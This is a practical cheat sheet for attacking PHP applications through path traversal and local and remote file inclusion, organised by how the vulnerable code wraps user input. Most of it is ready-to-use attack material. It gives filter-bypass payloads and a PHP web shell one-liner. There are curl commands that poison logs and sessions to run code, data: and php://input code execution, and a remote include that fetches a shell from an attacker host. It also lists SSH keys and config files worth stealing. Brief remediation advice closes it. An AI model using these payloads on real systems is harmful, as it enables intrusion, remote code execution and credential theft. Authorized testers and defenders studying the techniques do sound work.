---
title: File inclusion — Reference
brand: File <span>inclusion</span>
tagline: File inclusion and path traversal reference · by what the code adds to your text
sub: A parameter chooses the file. First a file of the system, then the site's own code, then a file you wrote
---
A practical reference for **path traversal**, **local file inclusion** and **remote file
inclusion**. It is organised by what the code puts around your text and by whether the function
only reads the file or runs it. Use only on systems you are authorized to test.

# Workflow

```
1. Find the parameter: page= file= lang= view= template= doc= path= theme= include= (GET, POST, cookies).
2. Ask for something that does not exist and read the error.
3. Read a file of the system: /etc/passwd, then /etc/hostname, /proc/self/environ.
4. Refused? Find out exactly what is refused, one thing at a time.
5. Does the function run PHP or only show it? Ask for another .php of the site.
6. Read the site's code and its configuration (php://filter).
7. If it runs PHP: find a file you can write a line into, or an address that carries code.
```

# What the error tells you {#errors}

| The warning says | It means |
|---|---|
| `include(nothing)` | nothing is added: wrappers and absolute paths are open |
| `include(nothing.php)` | `.php` is added after your text |
| `include(pages/nothing)` | a folder is put in front: `../` still walks out, wrappers do not work |
| `include(pages/nothing.php)` | both: the closed case |
| `readfile(...)`, `file_get_contents(...)`, `fopen(...)` | the file is only read: no shell from logs or uploads |
| `include`, `require`, `include_once`, `require_once` | the file is run |
| `in /var/www/html/index.php on line 12` | where the site lives |
| `Failed to open stream: Permission denied` | the file exists and you may not read it |
| `Failed to open stream: No such file or directory` | it does not exist |
| `open_basedir restriction in effect` | only the listed folders can be opened (commands you run are not bound by it) |
| `wrapper is disabled in the server configuration by allow_url_include=0` | `data:`, `php://input` and remote includes are off |

Does it run PHP? Ask for another `.php` file of the site (never the page itself: it would
include itself for ever). Source on the page: it only reads. Nothing, or the page's output: it runs.

# Path traversal {#traversal}

```
../../../../etc/passwd                 too many ../ is fine: / is its own parent
/etc/passwd                            absolute, when nothing is put in front
..\..\..\windows\win.ini               Windows takes both slashes
```

# Getting past a filter {#filters}

| The filter | What gets through |
|---|---|
| refuses `..` | an absolute path: `/etc/passwd` |
| removes `../` once | `....//....//etc/passwd` · `..././..././etc/passwd` |
| refuses `../` after one decoding | double encoding: `%252e%252e%252f` |
| refuses `/` | `..%5c` on Windows · encoding as above |
| the path must start with a folder | `/var/www/images/../../../etc/passwd` |
| the name must end in an extension | `../../etc/passwd%00.png` (PHP before 5.3.4) · a file that does end that way |
| adds an extension | wrappers that ignore it (below) · `%00` and long paths on very old PHP |
| refuses a word (`passwd`, `flag`) | `/etc/./passwd` · `/etc//passwd` · a wildcard does not work here: this is not a shell |
| a WAF on the query string | the same parameter in the body or in a cookie · mixed case in wrappers (`PhP://`) |

Encodings worth trying, in order: `../`, `..%2f`, `%2e%2e%2f`, `%252e%252e%252f`, `..%c0%af`.

# Reading the site's code {#source}

`include` runs PHP, so a `.php` file shows its output and not its source. A filter turns it
into something that is not PHP:

```
php://filter/convert.base64-encode/resource=config.php
php://filter/convert.base64-encode/resource=config          when .php is added for you
php://filter/read=string.rot13/resource=index.php           without the word base64
php://filter/zlib.deflate/convert.base64-encode/resource=x  compressed, for long files
```

Decode the long line (`base64 -d`). Then follow the code: every `include`, `require` and
configuration file it names is the next thing to read. Needs nothing in front of your text.

# Code in a file you can write to {#poisoning}

When the function runs PHP and a folder is in front of your text, wrappers are out. What is
left is a real file with a line of yours in it. Keep quotes out of the code: logs and
sessions escape them.

```php
<?php system($_GET[0]); ?>
```

| The file | How your line gets in | Path |
|---|---|---|
| web server's access log | the `User-Agent` header (or the path, or `Referer`) | `/var/log/apache2/access.log` · `/var/log/nginx/access.log` |
| web server's error log | a request for a page that does not exist | `/var/log/apache2/error.log` |
| session file | any field the site keeps in the session | `/var/lib/php/sessions/sess_<PHPSESSID>` · `/tmp/sess_<id>` |
| an upload | a picture with the code after its first bytes, or in a comment | wherever uploads are kept |
| SSH, FTP, mail logs | the user name, or the message | `/var/log/auth.log` · `/var/log/vsftpd.log` · `/var/mail/www-data` |
| `/proc/self/environ` | the `User-Agent`, on CGI | `/proc/self/environ` |

```bash
curl -s -o /dev/null -A '<?php system($_GET[0]); ?>' http://TARGET/
curl -s -G http://TARGET/ --data-urlencode 'page=../../../../var/log/apache2/access.log' --data-urlencode '0=id'

printf 'GIF89a<?php system($_GET[0]); ?>' > shell.gif          # then upload it and include it
```

One line of broken PHP in a log breaks every later include of it until the log rotates. Test
the payload somewhere else first.

# Code in the address {#wrappers}

They need nothing in front of your text and `allow_url_include = On`.

```
data:text/plain,<?php system($_GET[0]); ?>
data:text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWzBdKTsgPz4=        when < or ? is filtered
php://input                      with the code as the body of a POST request
expect://id                      only if the expect extension is loaded
```

```bash
curl -s -G http://TARGET/ --data-urlencode 'page=data:text/plain,<?php system($_GET[0]); ?>' --data-urlencode '0=id'
curl -s 'http://TARGET/?page=php://input&0=id' --data '<?php system($_GET[0]); ?>'
```

With `.php` added: `data:` in plain text still works (the extension ends up inside the
"file"), base64 and `php://input` do not. Inside a `data:` address a `+` means a space: write
`%2b`, or use base64.

With `allow_url_include = Off` and nothing in front, a chain of `php://filter` conversions can
still build PHP code out of nothing (`php_filter_chain_generator.py`). The chain is several
thousand characters long: it needs a parameter that accepts that.

# Remote file inclusion {#remote}

`allow_url_include = On` and nothing in front of your text. The server fetches your file and
runs it: serve the code as text, never as something your own server would run.

```bash
echo '<?php system($_GET[0]); ?>' > shell.txt && python3 -m http.server 8000
curl -s -G http://TARGET/ --data-urlencode 'page=http://ATTACKER:8000/shell.txt' --data-urlencode '0=id'
```

| In the way | Use |
|---|---|
| `.php` is added | end your address with `?` or `#`: `http://ATTACKER/shell.txt?` |
| `http` is refused | `ftp://ATTACKER/shell.txt` · `HTTP://` · on Windows a share: `\\ATTACKER\share\shell.php` |
| the server cannot reach you | `data:`, `php://input`, or a file of its own that repeats what you write |

Even with includes off, an address that is fetched is a server-side request: see SSRF.

# Archives: zip:// and phar:// {#archives}

For the closed case with `.php` added and nothing in front: the file you include is inside
a file you uploaded, and the archive can be called anything.

```bash
printf '<?php system($_GET[0]); ?>' > x.php
zip front.zip x.php && mv front.zip front.jpg
```

```
phar://uploads/front.jpg/x                 + .php added by the code   (zip or tar archive)
zip://uploads/front.jpg%23x                + .php                     (needs the zip extension)
```

# Which way is open {#which}

| Way | Nothing added | `.php` after | Folder in front | Both |
|---|:---:|:---:|:---:|:---:|
| Read any file | yes | no | yes, with `../` | no |
| Read PHP source with `php://filter` | yes | yes | no | no |
| `data:` (includes on) | yes | plain text only | no | no |
| `php://input` (includes on) | yes | no | no | no |
| Remote include (includes on) | yes | yes, ending in `?` | no | no |
| Log, session, uploaded picture | yes | no | yes, with `../` | no |
| Uploaded archive with `phar://` or `zip://` | yes | yes | no | no |
| A `.php` file you can write by another service | yes | yes | yes | yes |

# Files worth reading

```
/etc/passwd  /etc/hostname  /etc/hosts  /etc/os-release  /proc/self/environ  /proc/self/cmdline
/proc/self/cwd/index.php    /proc/self/fd/N       /proc/net/tcp
/etc/apache2/sites-enabled/000-default.conf   /etc/nginx/sites-enabled/default   /usr/local/etc/php/php.ini
/home/USER/.ssh/id_rsa  /home/USER/.bash_history  /root/.ssh/id_rsa
/var/www/html/.env  wp-config.php  config.php  .git/config  /var/www/html/.htpasswd
C:\Windows\win.ini  C:\Windows\System32\drivers\etc\hosts  C:\inetpub\wwwroot\web.config  C:\xampp\apache\logs\access.log
```

# When it is not PHP

Other stacks read the file and almost never run it, so it is traversal and nothing more:
read the application's source, its configuration and its keys.

```
Java      WEB-INF/web.xml   WEB-INF/classes/application.properties
Python    app.py   settings.py   /proc/self/environ
Node      package.json   .env   server.js
.NET      web.config   appsettings.json
```

# Reporting and fixing

- Show one file that proves it (`/etc/hostname` is kinder than `/etc/passwd`), the parameter and the request.
- Do not build paths from input. Map what the user sends to a list of known files: an index, not a name.
- If a name is unavoidable: `basename()`, then `realpath()`, then check that the result is inside the folder.
- `allow_url_include = Off`, `open_basedir` set, uploads outside the web root and never included, errors off in production.
